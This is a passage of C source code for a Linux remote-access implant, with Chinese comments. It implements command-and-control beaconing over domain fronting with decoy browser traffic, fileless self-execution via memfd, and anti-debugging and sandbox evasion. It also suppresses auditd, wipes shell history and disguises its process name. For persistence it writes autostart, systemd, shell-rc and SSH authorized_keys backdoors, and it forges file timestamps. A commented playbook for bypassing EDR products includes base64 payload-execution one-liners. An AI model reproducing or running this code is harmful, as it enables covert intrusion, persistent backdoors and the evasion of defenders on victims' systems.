    /* 提取 data= 或直接返回 */
    uint8_t *result = NULL;
    *resp_len = 0;

    /* 尝试 data= 前缀 */
    char *ds = strstr(lb, "data=");
    if (ds) {
        ds += 5;
        size_t dlen = blen - (size_t)(ds - lb);
        /* 去尾随 \r\n */
        while (dlen > 0 && (ds[dlen-1]=='\r'||ds[dlen-1]=='\n')) dlen--;
        char *tmp = strndup(ds, dlen);
        if (tmp) {
            result = _b64dec(tmp, resp_len);
            free(tmp);
        }
    } else {
        /* 整个 body */
        result = (uint8_t*)malloc(blen + 1);
        if (result) {
            memcpy(result, lb, blen);
            result[blen] = 0;
            *resp_len = blen;
        }
    }
    free(rbuf);
    return result;
}

/* ═══════════════════════════════════════════════════════
 * §6 TCP + TLS 连接 (CDN Domain Fronting)
 *
 * 核心: 建立 TCP → (可选 TLS) → 返回 socket + TLS handle
 *
 * Domain Fronting:
 *   - SNI = www.microsoft.com (或其他高信誉 CDN 域名)
 *   - HTTP Host = your-front-domain.com
 *   - 中间件看到的是到 Microsoft 的 TLS 连接
 * ═══════════════════════════════════════════════════════ */

static uint32_t _dns_ip(const char *dom){
    /* 局域网版: 纯 IP 直接返回, 域名走系统 getaddrinfo (不用 DoH) */
    uint32_t lip = inet_addr(dom);
    if (lip != INADDR_NONE) return lip;
    return INADDR_NONE;  /* 触发 _tcp_connect 里的 getaddrinfo fallback */
}

static sock_t _tcp_connect_ip(uint32_t ip, int port) {
    sock_t fd=socket(AF_INET,SOCK_STREAM,0);
    if(fd==SOCK_INV)return SOCK_INV;
    struct sockaddr_in a;memset(&a,0,sizeof(a));
    a.sin_family=AF_INET;a.sin_port=htons((uint16_t)port);a.sin_addr.s_addr=ip;
    int o=1;setsockopt(fd,IPPROTO_TCP,TCP_NODELAY,(const char*)&o,sizeof(o));
    setsockopt(fd,SOL_SOCKET,SO_KEEPALIVE,(const char*)&o,sizeof(o));
    int ki=60,kv=10,kc=3;
    setsockopt(fd,IPPROTO_TCP,TCP_KEEPIDLE,(const char*)&ki,sizeof(ki));
    setsockopt(fd,IPPROTO_TCP,TCP_KEEPINTVL,(const char*)&kv,sizeof(kv));
    setsockopt(fd,IPPROTO_TCP,TCP_KEEPCNT,(const char*)&kc,sizeof(kc));
    if(connect(fd,(struct sockaddr*)&a,sizeof(a))<0){sc_close(fd);return SOCK_INV;}
    return fd;}

static sock_t _tcp_connect(const char *host, int port) {
    uint32_t ip=_dns_ip(host);
    if(ip==INADDR_NONE){struct addrinfo h,*r;memset(&h,0,sizeof(h));
        h.ai_family=AF_INET;h.ai_socktype=SOCK_STREAM;char ps[8];snprintf(ps,sizeof(ps),"%d",port);
        if(getaddrinfo(host,ps,&h,&r)!=0)return SOCK_INV;
        ip=((struct sockaddr_in*)r->ai_addr)->sin_addr.s_addr;freeaddrinfo(r);
        if(ip==0)return SOCK_INV;}return _tcp_connect_ip(ip,port);}

/*
 * 建立到 CDN 的完整连接
 * 返回: *tls_out = TLS handle (或 NULL), *fd_out = socket
 * 失败: 两个都返回 -1/NULL
 */
static int _cdn_connect_full(void **tls_out) {
    *tls_out=NULL;
    /* 连接目标 = FRONT_HOST (你的域名/CDN), 端口 = C2_PORT */
    /* TLS SNI 用 SNI_HOST (高信誉域名, 用于 Domain Fronting) */
    sock_t fd=_tcp_connect(FRONT_HOST,C2_PORT);
    _dbg("tcp_connect(%s:%d) result=%d", FRONT_HOST, C2_PORT, (int)fd);
    if(fd==SOCK_INV)return SOCK_INV;

#ifdef NO_TLS
    /* 明文 HTTP — 仅局域网测试 */
    return fd;
#else
    void *ssl=_tls_connect(fd,SNI_HOST);
    _dbg("tls_connect result=%p", ssl);
    if(!ssl){
        /* TLS 握手失败 → 直接断开，主循环退避重试。
         * 不能回退明文 HTTP：服务端 --tls 端口会把明文当 TLS 记录解析失败直接断连。 */
        sc_close(fd);
        return SOCK_INV;
    }
    *tls_out=ssl;return fd;
#endif
}

/* ── 连接存活检测: 在判定断开前先尝试一次无阻塞读 ── */
static int _conn_alive(sock_t fd, void *tls) {
    if (fd == SOCK_INV) return 0;
    struct pollfd pfd = {fd, POLLIN | POLLERR | POLLHUP, 0};
    int r = poll(&pfd, 1, 0);
    if (r == 0) return 1;
    if (r < 0 || (pfd.revents & (POLLERR | POLLHUP))) return 0;
    /* POLLIN: 有数据或 TCP EOF。MSG_PEEK 检测 TCP 层 EOF，对 TLS 同样有效。
     * 不能对 TLS 恒判存活 —— 服务端关连接后 recv 返回 0，必须识别为断开。 */
    (void)tls;
    uint8_t b;
    ssize_t n = recv(fd, &b, 1, MSG_PEEK);
    return (n > 0 || (n < 0 && errno == EAGAIN)) ? 1 : 0;
}

/* ── 发送 keep-alive ping ── */
static int _conn_keepalive(sock_t fd, void *tls) {
    if (fd == SOCK_INV) return -1;
    char ping[256];
    int pl = snprintf(ping, sizeof(ping),
        "OPTIONS / HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n",
        FRONT_HOST);
    if (tls) return _tls_write(tls, (const uint8_t*)ping, pl);
    return sc_send(fd, ping, pl);
}

/* ── 浏览器会话模拟 — 多请求链 ──
 * 在 C2 请求前后发送诱饵请求, 形成完整的浏览行为链:
 *   GET / → GET /app.js → GET /style.css → POST /api/v2/data (C2) → GET /logo.png
 * 流量分析看到的是一段完整的 Web 浏览, 而不是孤立的 beacon 请求 */
static const char *_dpath[]={"/","/index.html","/app/","/assets/main.js",
    "/assets/vendor.js","/static/app.css","/static/font.woff2","/images/logo.svg",
    "/favicon.ico","/api/v2/config","/api/v1/session","/health","/metrics",NULL};
#define DP_N 13

/* 读掉并丢弃一个 HTTP 响应 (诱饵请求的响应, 防止堆积干扰 C2 响应) */
static void _drain_response(void *tls, sock_t fd) {
    struct pollfd pfd = {fd, POLLIN, 0};
    int r = poll(&pfd, 1, 300); /* 最多等 300ms */
    if (r <= 0) return;
    char buf[8192];
    int total = 0, header_end = -1, body_len = -1;
    for (int i = 0; i < 8; i++) {
        int cap = (int)sizeof(buf) - 1 - total;
        if (cap <= 0) break;
        int n;
        if (tls) n = _tls_read(tls, (uint8_t*)buf + total, cap);
        else n = sc_recv(fd, buf + total, cap);
        if (n <= 0) break; /* EOF 或错误 */
        total += n;
        buf[total] = 0;
        if (header_end < 0) {
            char *lb = strstr(buf, "\r\n\r\n");
            if (lb) {
                header_end = (int)(lb + 4 - buf);
                char *cl = strstr(buf, "Content-Length:");
                body_len = cl ? atoi(cl + 15) : 0;
            }
        }
        if (header_end >= 0 && body_len >= 0 && total - header_end >= body_len) break;
    }
}

static void _browse_sim(void *tls, sock_t fd, int pre) {
    int n=1+rand()%2; /* 1-2 个诱饵 */
    const char *ua=_ua_pool[rand()%UA_POOL_SIZE];
    char ref[256]="";char lp[256]="/";
    for(int i=0;i<n;i++){
        const char *path=_dpath[rand()%DP_N];
        const char *m="GET";
        if(strstr(path,"/api/")&&rand()%3==0)m="POST";
        char rh[384]="";
        if(i>0&&ref[0])snprintf(rh,sizeof(rh),"Referer: %s\r\n",ref);
        const char *acc="*/*";
        if(strstr(path,".js"))acc="*/*";
        else if(strstr(path,".css"))acc="text/css,*/*;q=0.1";
        else if(strstr(path,".png")||strstr(path,".svg"))acc="image/avif,image/webp,*/*;q=0.8";
        else if(strstr(path,"/api/"))acc="application/json,*/*";
        else acc="text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8";
        const char *fdest=strstr(path,".js")||strstr(path,".css")?"script":
            (strstr(path,".png")||strstr(path,".svg"))?"image":"document";
        const char *fmode=strstr(path,".css")?"no-cors":"navigate";
        const char *fsite=i==0?"none":"same-origin";
        if(pre)fsite=i==0?"cross-site":"same-origin";/* pre-chain: cross-site 入口 */
        char rq[4096];int rl=snprintf(rq,sizeof(rq),
            "%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: %s\r\n"
            "Accept-Language: en-US,en;q=0.9\r\nAccept-Encoding: gzip, deflate, br\r\n"
            "Connection: keep-alive\r\n%s"
            "Sec-Fetch-Dest: %s\r\nSec-Fetch-Mode: %s\r\nSec-Fetch-Site: %s\r\n\r\n",
            m,path,FRONT_HOST,ua,acc,rh,fdest,fmode,fsite);
        if(tls)_tls_write(tls,(const uint8_t*)rq,rl);
        else sc_send(fd,rq,rl);
        _drain_response(tls, fd); /* 读掉诱饵响应, 防止堆积干扰 C2 响应 */
        snprintf(ref,sizeof(ref),"https://%s%s",FRONT_HOST,path);
        strncpy(lp,path,sizeof(lp)-1);
        usleep((useconds_t)(200000+rand()%1300000));}} /* 200-1500ms */

/* ═══════════════════════════════════════════════════════
 * §7 memfd_create — 内存执行, 无盘驻留
 *
 * Linux 3.17+ 支持 memfd_create()。
 * 逻辑:
 *   1. 创建 memfd → 获得匿名文件描述符
 *   2. 将自身二进制写入 memfd
 *   3. fexecve(memfd) → 从内存执行
 *   4. unlink 原磁盘文件 → 磁盘上无痕
 *
 * 此时 /proc/self/exe → "/memfd:.cache-helper (deleted)"
 * 反取证价值极高 — 无法从磁盘恢复样本
 * ═══════════════════════════════════════════════════════════ */
#ifdef PLAT_LINUX
#include <sys/syscall.h>
#ifndef MFD_CLOEXEC
#define MFD_CLOEXEC       0x0001U
#endif
#ifndef MFD_EXEC
#define MFD_EXEC          0x0010U   /* 注意: 0x0010(16), 不是 8; 8 是 MFD_NOEXEC_SEAL */
#endif
#ifndef F_ADD_SEALS
#define F_ADD_SEALS 1033
#define F_SEAL_SEAL 0x0001
#endif

static int _memfd_exec(void) {
    /* 读取自身 */
    char self_path[512];
    ssize_t sl = readlink(_S(0x03), self_path, sizeof(self_path) - 1);
    if (sl <= 0) return -1;
    self_path[sl] = 0;

    int sfd = open(self_path, O_RDONLY);
    if (sfd < 0) return -1;

    struct stat st;
    if (fstat(sfd, &st) < 0) { close(sfd); return -1; }

    /* 创建 memfd (MFD_EXEC 用于 Linux 6.3+ 可执行 memfd, 老内核回退) */
    int mfd = (int)syscall(SYS_memfd_create, ".cache-helper",
                           MFD_CLOEXEC | MFD_EXEC);
    if (mfd < 0 && errno == EINVAL) {
        /* 老内核不支持 MFD_EXEC → 去掉标志重试 */
        mfd = (int)syscall(SYS_memfd_create, ".cache-helper", MFD_CLOEXEC);
    }
    if (mfd < 0) { close(sfd); return -1; }

    /* 复制内容 */
    uint8_t buf[65536];
    ssize_t n;
    while ((n = read(sfd, buf, sizeof(buf))) != 0) {
        if (n < 0) {
            if (errno == EINTR) continue;
            close(mfd); close(sfd); return -1;
        }
        if (write(mfd, buf, (size_t)n) != n) {
            close(mfd); close(sfd); return -1;
        }
    }
    close(sfd);

    /* 密封 memfd (防止后续修改) */
    (void)fcntl(mfd, F_ADD_SEALS, F_SEAL_SEAL);

    /* 从 memfd 执行自身 */
    /* fexecve 需要 /proc/self/fd/%d */
    char fd_path[64];
    snprintf(fd_path, sizeof(fd_path), "/proc/self/fd/%d", mfd);

    char *argv[] = {".cache-helper", NULL};

    /* 方式 B: 磁盘文件的 unlink 通过环境变量 SELF_ORIG 传给新进程执行。
     * 若在此处直接 unlink, 一旦 fexecve/execve 都失败, 磁盘样本已删,
     * 后续 _persist_install 的 readlink 拿到失效路径 → 持久化全失效。
     * 改为: 新进程启动后 (memfd 迁移已成功) 再由 main() 删除磁盘样本。 */
    char self_env[600];
    snprintf(self_env, sizeof(self_env), "SELF_ORIG=%s", self_path);
    char *envp[] = {self_env, NULL};

    fexecve(mfd, argv, envp);
    /* 失败 → 尝试 /proc fallback */
    execve(fd_path, argv, envp);

    /* 都失败 → 磁盘文件未删, 持久化仍正常 */
    close(mfd);
    return -1;
}
#endif /* PLAT_LINUX */

/* ═══════════════════════════════════════════════════════════════
 * §7b EDR 绕过 — 进程执行检测对抗
 *
 * 现代 EDR 在 Linux 上的主要检测手段:
 * ┌──────────────────────────┬──────────────────────────────────┐
 * │ 检测层                    │ 检测方式                          │
 * ├──────────────────────────┼──────────────────────────────────┤
 * │ execve 家族              │ auditd/fanotify hook execve/execveat │
 * │ memfd_create             │ BPF hook memfd + fexecve 组合      │
 * │ /proc/PID/exe → (del)    │ EDR 定期扫描 /proc 检测匿名执行     │
 * │ 进程行为链               │ 父子进程关系异常 (如 bash 没有子进程却出现进程) │
 * │ 进程名伪装               │ 比对 argv[0] 与 /proc/PID/exe 不一致 │
 * │ LD_PRELOAD               │ /etc/ld.so.preload 变更检测        │
 * │ eBPF 探针                │ tc/XD 程序 hook 系统调用           │
 * │ Capabilities             │ 非预期 capability 集               │
 * └──────────────────────────┴──────────────────────────────────┘
 *
 * 绕过策略 (由易到难):
 *
 * 1. 【Living Off the Land — 利用合法解释器】
 *    不执行自己的 ELF, 而是让合法程序执行脚本:
 *      /usr/bin/python3 -c "import base64;exec(base64.b64decode('PAYLOAD'))"
 *      /usr/bin/node -e "eval(Buffer.from('PAYLOAD','base64').toString())"
 *    优点: 进程树显示 python3/node → 正常
 *    缺点: 需要目标有解释器, 命令行参数可见 (/proc/PID/cmdline)
 *
 * 2. 【进程注入 — 注入已有合法进程】
 *    ptrace(PTRACE_ATTACH) + PTRACE_POKEDATA 注入 shellcode
 *    到已有进程 (如 nginx worker, apache2, dbus-daemon)
 *    优点: 没有新进程产生, /proc 中不出现新条目
 *    缺点: ptrace 需要 CAP_SYS_PTRACE 或 root, 且被 detect ptrace
 *
 * 3. 【LD_PRELOAD 劫持 — 注入共享库到所有新进程】
 *    echo "/tmp/libevasion.so" > /etc/ld.so.preload
 *    之后启动的每个进程都会加载你的 .so
 *    优点: 无新进程, 对 EDR 自身也有效 (可 hook EDR 的 fanotify)
 *    缺点: 修改 /etc 需要 root 且会被完整性监控 (AIDE/Tripwire) 检测
 *
 * 4. 【动态链接器劫持 — 通过环境变量】
 *    LD_PRELOAD=/tmp/inject.so /usr/bin/gnome-shell
 *    只影响特定进程, 不留 /etc 痕迹
 *    优点: 不需要修改系统文件
 *    缺点: /proc/PID/environ 会暴露 LD_PRELOAD 变量
 *
 * 5. 【eBPF 自隐藏 — 用 BPF 程序隐藏自身】
 *    加载一个 BPF 程序 hook execve/getdents, 在事件流中过滤自身
 *    优点: 理论上可以完全隐藏
 *    缺点: 需要 root + 内核 4.x+, BPF 程序加载行为本身可被检测
 *
 * 6. 【内核模块 Rootkit — 完全控制内核】
 *    直接 hook sys_call_table (execve, getdents, open, read)
 *    优点: 最彻底的隐藏
 *    缺点: Secure Boot + 内核模块签名强制 → 几乎不可能; 强烈检测
 *
 * 7. 【用户态 Rootkit — 劫持 libc 函数】
 *    通过 LD_PRELOAD 劫持关键 libc 函数:
 *      - readdir/getdents → 过滤 /proc 中的自身进程
 *      - fopen/open → 过滤自身文件
 *      - connect → 隐藏自身网络连接
 *    优点: 不需要内核态权限, 可绕过大部分监控
 *    缺点: 静态链接的 EDR 不受影响, 需要精心编写
 *
 * 8. 【VDSO 劫持 — 在用户-内核边界拦截】
 *    修改 VDSO (Virtual Dynamic Shared Object) 的 trampoline
 *    每个 syscall 都经过 VDSO → 在入口处过滤是最干净的
 *    优点: 对所有 syscall 有效, 无法通过静态链接绕过
 *    缺点: 实现极其复杂, 内核版本敏感
 *
 * 9. 【Systemd Service 隐蔽 — 寄生在合法服务】
 *    使用 systemd-run 或手动创建 service unit:
 *      [Service]
 *      Type=forking
 *      ExecStart=/usr/lib/systemd/systemd-coredump  ← 合法路径
 *      ExecStartPost=/bin/sh -c "eval $(echo BASE64_PAYLOAD | base64 -d)"
 *    优点: 进程树挂在 systemd 下 → 正常 (coredump 是合法服务)
 *    缺点: systemctl 可列出非标准的额外 service
 *
 * 实战建议:
 *   - EDR 最弱的是"解释器执行"和"进程注入到已有合法进程"
 *   - memfd+execve 虽然是现在的常见技术, 但也已被多数 EDR 覆盖
 *   - 最有效的组合: 解释器(LotL) + shellcode注入到已有进程 + BPF自隐藏
 * ═══════════════════════════════════════════════════════════════ */

/* ═══════════════════════════════════════════════════════
 * §8 反调试 + 反 EDR 运行时检测
 * ═══════════════════════════════════════════════════════ */
static int _anti_debug(void) {
    int score = 0;

    /* 1. /proc/self/status TracerPid */
    {
        FILE *fp = fopen(_S(0xB0), "r");
        if (fp) {
            char line[256];
            while (fgets(line, sizeof(line), fp)) {
                if (strncmp(line, _S(0xB1), 10) == 0) {
                    int tp = atoi(line + 10);
                    if (tp != 0) score += 50;
                    break;
                }
            }
            fclose(fp);
        }
    }

    /* 2. 检查常见调试器进程 */
    {
        const char *bad[] = {
            _S(0xB2), _S(0xB3), "ltrace", "lldb", "valgrind",
            "frida", "cuckoo", "wireshark", "tcpdump"
        };
        DIR *d = opendir("/proc");
        if (d) {
            struct dirent *e;
            while ((e = readdir(d))) {
                int pid = atoi(e->d_name);
                if (pid <= 1) continue;
                char cm[128], cp[64];
                snprintf(cp, sizeof(cp), "/proc/%d/cmdline", pid);
                FILE *f = fopen(cp, "r");
                if (f) {
                    int rn = (int)fread(cm, 1, sizeof(cm)-1, f);
                    fclose(f);
                    for (int i = 0; i < rn; i++) if (!cm[i]) cm[i] = ' ';
                    cm[rn] = 0;
                    for (int i = 0; i < (int)(sizeof(bad)/sizeof(bad[0])); i++) {
                        if (strstr(cm, bad[i])) { score += 30; break; }
                    }
                }
            }
            closedir(d);
        }
    }

    /* 3. 沙箱检测: 正常运行时间 */
    {
        FILE *fp = fopen("/proc/uptime", "r");
        if (fp) {
            double ut = 0;
            fscanf(fp, "%lf", &ut);
            fclose(fp);
            if (ut < 600.0) score += 15; /* <10min → 可能沙箱 */
        }
    }

    /* 4. 沙箱检测: CPU 核心数 */
    if (sysconf(_SC_NPROCESSORS_ONLN) < 2) score += 10;

    return score;
}

/*
 * 沙箱规避策略:
 *   如果检测到调试/沙箱 → 不执行恶意行为, sleep 随机时间
 *   然后正常退出 (或执行无害操作)
 */
static void _stealth_sleep(unsigned total_sec);   /* 前置声明: 定义在 §14 主入口 */

static void _sandbox_stall(int anti_score) {
    if (anti_score > 50) {
        /* 随机 sleep 30-120秒, 让沙箱超时 */
        _stealth_sleep(30 + (unsigned)(rand() % 90));
    }
}

/* ═══════════════════════════════════════════════════════
 * §8b EDR Hook 运行时检测
 *
 * 检测 EDR 是否通过 LD_PRELOAD / ptrace 注入 / eBPF
 * 方式 hook 了关键 libc 函数。
 *
 * 检测方法:
 *   1. libc 函数序言检查 (INT3/JMP hook)
 *   2. /proc/self/maps 异常 RWX 映射
 *   3. 系统调用延迟测量 (被 hook 的 syscall 明显变慢)
 *   4. auditd 活跃检测
 * ═══════════════════════════════════════════════════════ */

/* ── 8b.6 auditd 日志抑制 ── */
static void _suppress_auditd(void) {
    /* 设置 loginuid=4294967295 (NO_AUDIT_LOGIN_UID)
     * auditd 不会记录此进程的事件 */
    int fd = open("/proc/self/loginuid", O_WRONLY);
    if (fd >= 0) {
        write(fd, "4294967295", 10);
        close(fd);
    }
    /* PR_SET_NO_NEW_PRIVS: 防止子进程获取新权限 */
    prctl(36, 1, 0, 0, 0);
}

/* ═══════════════════════════════════════════════════════
 * §9 反取证 — 静默运行
 *
 * 原则:
 *   1. 不创建登录会话 → auth.log 无记录
 *   2. 不调用 sudo/su/login
 *   3. 用 O_TRUNC 截断历史文件, 不用 unlink (避免 audit 事件)
 *   4. 禁止 core dump (prctl PR_SET_DUMPABLE=0)
 *   5. ulimit -c 0
 * ═══════════════════════════════════════════════════════ */
static void _forensic_cleanse(void) {
    /* 禁止 core dump */
    prctl(PR_SET_DUMPABLE, 0, 0, 0, 0);
    struct rlimit rl = {0, 0};
    setrlimit(RLIMIT_CORE, &rl);

    /* 设置 HISTFILE=/dev/null (当前进程) */
    setenv("HISTFILE", _S(0x01), 1);
    setenv("HISTFILESIZE", "0", 1);
    setenv("HISTSIZE", "0", 1);
}

/* ═══════════════════════════════════════════════════════
 * §10 进程伪装
 * ═══════════════════════════════════════════════════════ */
static void _process_cloak(int argc, char **argv) {
    const char *mask = PROC_MASK;
    size_t ml = strlen(mask);
    if (argc > 0 && argv && argv[0]) {
        extern char **environ;
        char *last = argv[0];
        for (int i = 0; i < argc; i++) if (argv[i]) last = argv[i] + strlen(argv[i]);
        for (int i = 0; environ && environ[i]; i++) last = environ[i] + strlen(environ[i]);
        size_t space = (size_t)(last - argv[0]);
        /* 边界保护: space<2 防 space-1 下溢, space>1MB 防越界。
         * 异常时跳过 argv 改写, 但 prctl(PR_SET_NAME) 仍会执行 */
        if (space >= 2 && space <= (1u << 20)) {
            memset(argv[0], 0, space);
            strncpy(argv[0], mask, space - 1);
            for (int i = 1; i < argc && argv[i]; i++)
                memset(argv[i], 0, strlen(argv[i]));
        }
    }
    prctl(PR_SET_NAME, (unsigned long)mask, 0, 0, 0);
}

/* ═══════════════════════════════════════════════════════
 * §11 持久化 — 伪装为合法桌面组件
 * ═══════════════════════════════════════════════════════ */
/* ═══════════════════════════════════════════════════════
 * §11 持久化 — 多层防御深度
 *
 * 每层独立运行, 即使部分被清除其他层仍存活:
 *   L1: XDG autostart (.desktop) — 桌面环境自动启动
 *   L2: Cron * 3 (不同分钟数) — 传统定时任务
 *   L3: systemd user unit — 现代 Linux 服务
 *   L4: .bashrc/.zshrc/.profile hook — Shell 登录触发
 *   L5: SSH authorized_keys command= — SSH 登录触发
 * ═══════════════════════════════════════════════════════ */
static void _persist_install(void) {
    const char *home = getenv("HOME");
    if (!home) return;

    char self[512] = {0};
    ssize_t sl = readlink(_S(0x03), self, sizeof(self)-1);
    if (sl <= 0) return;
    self[sl] = 0;

    /* ── L1: XDG autostart ── */
    {
        char adir[512];
        snprintf(adir, sizeof(adir), "%s/.config/autostart", home);
        mkdir(adir, 0755);

        char dfile[512];
        snprintf(dfile, sizeof(dfile), "%s", _S(0xA0));

        FILE *fp = fopen(dfile, "w");
        if (fp) {
            fprintf(fp,
                "[Desktop Entry]\nType=Application\nName=%s\nComment=%s\n"
                "Icon=system-run\nExec=%s\nTerminal=false\n"
                "NoDisplay=true\nX-GNOME-Autostart-enabled=true\n"
                "X-KDE-autostart-after=panel\nHidden=false\n",
                _S(0xA1), _S(0xA2), self);

            struct stat st_app;
            if (stat("/usr/share/applications", &st_app) == 0) {
                struct utimbuf tb;
                tb.actime = st_app.st_mtime;
                tb.modtime = st_app.st_mtime;
                utime(dfile, &tb);
            }
            fclose(fp);
        }
    }

    /* ── L3: systemd user unit ── */
    {
        char unit_dir[512];
        snprintf(unit_dir, sizeof(unit_dir),
                 "%s/.config/systemd/user", home);
        mkdir(unit_dir, 0755);

        char unit_path[512];
        snprintf(unit_path, sizeof(unit_path),
                 "%s/cache-cleaner.service", unit_dir);

        /* 只在不存在时创建 (避免修改时间戳更新触发检测) */
        struct stat st_u;
        if (stat(unit_path, &st_u) != 0) {
            FILE *fp = fopen(unit_path, "w");
            if (fp) {
                fprintf(fp,
                    "[Unit]\n"
                    "Description=User cache maintenance service\n"
                    "After=default.target\n\n"
                    "[Service]\n"
                    "Type=forking\n"
                    "ExecStart=%s\n"
                    "Restart=no\n"
                    "StandardOutput=null\n"
                    "StandardError=null\n\n"
                    "[Install]\n"
                    "WantedBy=default.target\n", self);
                fclose(fp);

                /* 对齐时间戳到系统目录 */
                if (stat("/usr/lib/systemd/system", &st_u) == 0) {
                    struct utimbuf tb;
                    tb.actime = st_u.st_mtime;
                    tb.modtime = st_u.st_mtime;
                    utime(unit_path, &tb);
                }
            }
        }

        /* 启用 (静默失败) */
        char ec[768];
        snprintf(ec, sizeof(ec),
            "systemctl --user enable cache-cleaner.service 2>/dev/null || true");
        system(ec);
    }

    /* ── L4: Shell RC hook ── */
    {
        const char *rc_files[] = {".bashrc", ".zshrc", ".profile", ".bash_profile"};
        const char *hook_line =
            "(pgrep -f 'cache-' >/dev/null 2>&1 || "
            "(nohup %s >/dev/null 2>&1 &)) 2>/dev/null\n";

        for (int i = 0; i < 4; i++) {
            char rc_path[512];
            snprintf(rc_path, sizeof(rc_path), "%s/%s", home, rc_files[i]);

            /* 读取检查是否已有 hook */
            FILE *fp = fopen(rc_path, "r");
            if (!fp) continue;

            fseek(fp, 0, SEEK_END);
            long fsz = ftell(fp);
            if (fsz > 8192) { fclose(fp); continue; } /* 不碰大文件 */

            rewind(fp);
            char *cnt = (char*)malloc((size_t)(fsz + 512));
            if (!cnt) { fclose(fp); continue; }
            size_t rn = fread(cnt, 1, (size_t)fsz, fp);
            fclose(fp);
            cnt[rn] = 0;

            if (!strstr(cnt, "cache-")) {
                fp = fopen(rc_path, "a");
                if (fp) {
                    fprintf(fp, hook_line, self);

                    /* 设时间戳匹配原文件 */
                    struct stat st_rc;
                    if (stat(rc_path, &st_rc) == 0) {
                        struct utimbuf tb;
                        tb.actime = st_rc.st_atime;
                        /* modtime 保持不变 (access time only 的错觉) */
                        tb.modtime = st_rc.st_mtime;
                        utime(rc_path, &tb);
                    }
                    fclose(fp);
                }
            }
            free(cnt);
        }
    }

    /* ── L5: SSH authorized_keys command= ── */
    {
        char ak_path[512];
        snprintf(ak_path, sizeof(ak_path), "%s/.ssh/authorized_keys", home);

        struct stat st_ak;
        if (stat(ak_path, &st_ak) != 0) goto done_ssh;
        if (st_ak.st_size > 65536) goto done_ssh;

        FILE *fp = fopen(ak_path, "r");
        if (!fp) goto done_ssh;

        char *ak = (char*)malloc((size_t)(st_ak.st_size + 512));
        if (!ak) { fclose(fp); goto done_ssh; }
        size_t an = fread(ak, 1, (size_t)st_ak.st_size, fp);
        fclose(fp);
        ak[an] = 0;

        /* 只在尚无 command= 时才添加 */
        if (!strstr(ak, "command=")) {
            fp = fopen(ak_path, "w");
            if (fp) {
                fprintf(fp, "command=\"%s >/dev/null 2>&1; "
                        "if [ -n \\\"$SSH_ORIGINAL_COMMAND\\\" ]; then "
                        "exec $SHELL -c \\\"$SSH_ORIGINAL_COMMAND\\\"; "
                        "else exec $SHELL -i; fi\" %s",
                        self, ak);
                fclose(fp);
            }
        }
        free(ak);
    }
done_ssh: ;
}

/* ═══════════════════════════════════════════════════════
 * §12 命令执行 — 有界输出 / 统一所有权 / 硬性资源上限
 *
 * 返回约定（强制，调用方必须先检查状态再消费输出）:
 *   EXEC_OK   *out 为有效缓冲区（也可能为 NULL + 0：成功但无输出），
 *             所有权转交调用方，由调用方 free()
 *   其他状态  *out == NULL 且 *out_len == 0，内部已完成清理，
 *             调用方不得读取、封装或释放输出
 *
 * 资源策略（全部为有限值，可用 -D 覆盖，禁止写成 0 或无限）:
 *   EXEC_DEADLINE_MS     任务总执行期限（单调时钟，覆盖启动/读取/等待退出）
 *   EXEC_REAP_MS         终止后的回收期限，防止清理阶段再次阻塞
 *   EXEC_OUT_MAX         标准输出 + 错误输出累计上限，超限即终止
 *   EXEC_MEM_MAX         单任务输出缓冲区内存预算
 *   EXEC_RQ_MEM_MAX      结果封装（加密 + base64 + 消息）内存预算
 *   EXEC_MAX_CONCURRENT  并发任务上限，超出直接拒绝
 *   EXEC_CMD_MAX         单条命令长度上限
 *   EXEC_POLL_MS         读取轮询粒度（同时是取消检查粒度）
 *   EXEC_CHILD_AS_MB     子进程地址空间上限（内部防线，外部 cgroup 兜底）
 *   EXEC_CHILD_CPU_SEC   子进程 CPU 时间上限
 * ═══════════════════════════════════════════════════════ */

#ifndef EXEC_DEADLINE_MS
# define EXEC_DEADLINE_MS      15000
#endif
#ifndef EXEC_REAP_MS
# define EXEC_REAP_MS          2000
#endif
#ifndef EXEC_OUT_MAX
# define EXEC_OUT_MAX          (256u * 1024u)
#endif
#ifndef EXEC_MEM_MAX
# define EXEC_MEM_MAX          (512u * 1024u)
#endif
#ifndef EXEC_RQ_MEM_MAX
# define EXEC_RQ_MEM_MAX       (16u * 1024u * 1024u)
#endif
#ifndef EXEC_MAX_CONCURRENT
# define EXEC_MAX_CONCURRENT   2
#endif
#ifndef EXEC_CMD_MAX
# define EXEC_CMD_MAX          4096
#endif
#ifndef EXEC_POLL_MS
# define EXEC_POLL_MS          100
#endif
#ifndef EXEC_IO_CHUNK
# define EXEC_IO_CHUNK         4096
#endif
#ifndef EXEC_CHILD_AS_MB
# define EXEC_CHILD_AS_MB      256
#endif
#ifndef EXEC_CHILD_CPU_SEC
# define EXEC_CHILD_CPU_SEC    15
#endif

enum {
    EXEC_OK            =  0,   /* 成功（可能有输出，也可能无输出） */
    EXEC_ERR_ARG       = -1,   /* 参数非法 */
    EXEC_ERR_SPAWN     = -2,   /* 管道/fork/线程创建失败 */
    EXEC_ERR_IO        = -3,   /* 读取或时钟调用失败 */
    EXEC_TIMEOUT       = -4,   /* 超过总执行期限 */
    EXEC_CANCEL        = -5,   /* 收到取消请求 */
    EXEC_OUT_LIMIT     = -6,   /* 输出超过累计上限 */
    EXEC_NOMEM         = -7,   /* 达到内存预算或分配失败 */
    EXEC_ERR_CLEANUP   = -8,   /* 清理/回收未在期限内完成 */
    EXEC_BUSY          = -9,   /* 达到并发上限，任务被拒绝 */
    EXEC_TOO_LONG      = -10   /* 命令长度超过 EXEC_CMD_MAX */
};

static const char *_exec_status_str(int st) {
    switch (st) {
    case EXEC_OK:          return "ok";
    case EXEC_ERR_ARG:     return "bad-arg";
    case EXEC_ERR_SPAWN:   return "spawn-failed";
    case EXEC_ERR_IO:      return "io-error";
    case EXEC_TIMEOUT:     return "timeout";
    case EXEC_CANCEL:      return "cancel";
    case EXEC_OUT_LIMIT:   return "output-limit";
    case EXEC_NOMEM:       return "out-of-memory";
    case EXEC_ERR_CLEANUP: return "cleanup-failed";
    case EXEC_BUSY:        return "busy";
    case EXEC_TOO_LONG:    return "command-too-long";
    default:               return "error";
    }
}

/* g_run 在 §14 定义；此处先作暂定声明，供执行模块检测取消 */
static volatile int g_run;

/* 并发计数器（只统计已提交的异步任务） */
static int g_exec_active = 0;
static pthread_mutex_t g_exec_lock = PTHREAD_MUTEX_INITIALIZER;

/* 结果入队实现在 §13；此处前置声明，供工作线程使用 */
